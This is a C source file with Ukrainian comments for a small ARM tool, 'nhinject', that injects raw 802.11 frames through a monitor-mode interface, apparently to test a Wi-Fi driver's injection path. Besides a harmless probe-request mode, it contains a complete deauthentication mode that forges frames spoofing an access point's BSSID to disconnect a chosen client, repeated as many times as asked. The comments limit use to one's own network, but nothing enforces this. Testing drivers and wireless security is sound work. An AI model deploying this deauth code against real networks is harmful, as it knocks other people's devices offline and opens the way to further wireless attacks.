/*
 * nhinject — відправник кадрів через інтерфейс монітора (AF_PACKET на wlan0).
 * Перевіряє ін'єкцію драйвера: кадр іде в ndo_start_xmit монітора -> wma_injection_tx.
 * armv7, статичний. Передачі лише у власній мережі користувача.
 *
 *   nhinject <iface> probe  <src_mac> [count]
 *   nhinject <iface> deauth <dst_mac> <bssid> [count] [reason]
 *
 * probe  — probe request із широкомовним адресатом (нікого не від'єднує; лише доказ передачі).
 * deauth — deauth від імені bssid до dst (від'єднує клієнта; лише у власній мережі).
 */
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <errno.h>
#include <sys/socket.h>
#include <sys/ioctl.h>
#include <netpacket/packet.h>
#include <net/if.h>
#include <net/ethernet.h>
#include <arpa/inet.h>

static int parse_mac(const char *s, unsigned char m[6])
{
	unsigned int v[6];
	if (sscanf(s, "%x:%x:%x:%x:%x:%x", &v[0], &v[1], &v[2], &v[3], &v[4],
		   &v[5]) != 6)
		return -1;
	for (int i = 0; i < 6; i++)
		m[i] = (unsigned char)v[i];
	return 0;
}

/* Мінімальний radiotap: version 0, len 8, present 0 (без полів). Драйвер його зніме. */
static int add_radiotap(unsigned char *b)
{
	b[0] = 0;          /* it_version */
	b[1] = 0;          /* it_pad */
	b[2] = 8; b[3] = 0; /* it_len = 8 (LE) */
	b[4] = 0; b[5] = 0; b[6] = 0; b[7] = 0; /* it_present = 0 */
	return 8;
}

int main(int argc, char **argv)
{
	if (argc < 4) {
		fprintf(stderr,
			"usage: %s <iface> probe <src_mac> [count]\n"
			"       %s <iface> deauth <dst_mac> <bssid> [count] [reason]\n",
			argv[0], argv[0]);
		return 2;
	}
	const char *iface = argv[1];
	const char *mode = argv[2];
	unsigned char frame[256];
	int flen = add_radiotap(frame);
	unsigned char *w = frame + flen;
	int count = 1, reason = 7;
	unsigned char a1[6], a2[6], a3[6];
	const unsigned char bcast[6] = {0xff, 0xff, 0xff, 0xff, 0xff, 0xff};

	if (!strcmp(mode, "probe")) {
		if (parse_mac(argv[3], a2))
			{ fprintf(stderr, "bad src_mac\n"); return 2; }
		if (argc >= 5) count = atoi(argv[4]);
		memcpy(a1, bcast, 6);
		memcpy(a3, bcast, 6);
		/* 802.11 header */
		*w++ = 0x40; *w++ = 0x00;      /* FC: mgmt, probe req */
		*w++ = 0x00; *w++ = 0x00;      /* duration */
		memcpy(w, a1, 6); w += 6;      /* addr1 DA = bcast */
		memcpy(w, a2, 6); w += 6;      /* addr2 SA */
		memcpy(w, a3, 6); w += 6;      /* addr3 BSSID = bcast */
		*w++ = 0x00; *w++ = 0x00;      /* seq */
		/* body: SSID (wildcard) + supported rates */
		*w++ = 0x00; *w++ = 0x00;      /* SSID len 0 */
		*w++ = 0x01; *w++ = 0x04;      /* rates */
		*w++ = 0x82; *w++ = 0x84; *w++ = 0x8b; *w++ = 0x96;
	} else if (!strcmp(mode, "deauth")) {
		if (argc < 5) { fprintf(stderr, "deauth needs dst and bssid\n"); return 2; }
		if (parse_mac(argv[3], a1) || parse_mac(argv[4], a3))
			{ fprintf(stderr, "bad mac\n"); return 2; }
		memcpy(a2, a3, 6);             /* SA = BSSID (impersonate AP) */
		if (argc >= 6) count = atoi(argv[5]);
		if (argc >= 7) reason = atoi(argv[6]);
		*w++ = 0xc0; *w++ = 0x00;      /* FC: mgmt, deauth */
		*w++ = 0x00; *w++ = 0x00;      /* duration */
		memcpy(w, a1, 6); w += 6;      /* addr1 DA = client */
		memcpy(w, a2, 6); w += 6;      /* addr2 SA = bssid */
		memcpy(w, a3, 6); w += 6;      /* addr3 BSSID */
		*w++ = 0x00; *w++ = 0x00;      /* seq */
		*w++ = (unsigned char)(reason & 0xff);
		*w++ = (unsigned char)((reason >> 8) & 0xff);
	} else {
		fprintf(stderr, "mode must be probe or deauth\n");
		return 2;
	}
	flen = w - frame;

	int fd = socket(AF_PACKET, SOCK_RAW, htons(ETH_P_ALL));
	if (fd < 0) { perror("socket"); return 1; }
	/* Віддавати кадр драйверу напряму, в обхід черги qdisc (інакше монітор
	 * відкидає кадр до ndo_start_xmit). PACKET_QDISC_BYPASS = 20. */
	int one = 1;
	if (setsockopt(fd, SOL_PACKET, 20 /*PACKET_QDISC_BYPASS*/, &one,
		       sizeof(one)) < 0)
		fprintf(stderr, "qdisc_bypass: %s (продовжую)\n", strerror(errno));
	struct ifreq ifr;
	memset(&ifr, 0, sizeof(ifr));
	strncpy(ifr.ifr_name, iface, IFNAMSIZ - 1);
	if (ioctl(fd, SIOCGIFINDEX, &ifr) < 0) { perror("SIOCGIFINDEX"); return 1; }
	struct sockaddr_ll sll;
	memset(&sll, 0, sizeof(sll));
	sll.sll_family = AF_PACKET;
	sll.sll_ifindex = ifr.ifr_ifindex;
	sll.sll_halen = 6;
	memcpy(sll.sll_addr, a1, 6);

	int sent = 0, fail = 0;
	for (int i = 0; i < count; i++) {
		ssize_t n = sendto(fd, frame, flen, 0,
				   (struct sockaddr *)&sll, sizeof(sll));
		if (n == flen) sent++;
		else { fail++; if (fail <= 2) fprintf(stderr, "sendto: %s\n", strerror(errno)); }
		usleep(20000);
	}
	printf("NHINJECT mode=%s iface=%s len=%d sent=%d fail=%d\n",
	       mode, iface, flen, sent, fail);
	close(fd);
	return fail && !sent ? 1 : 0;
}
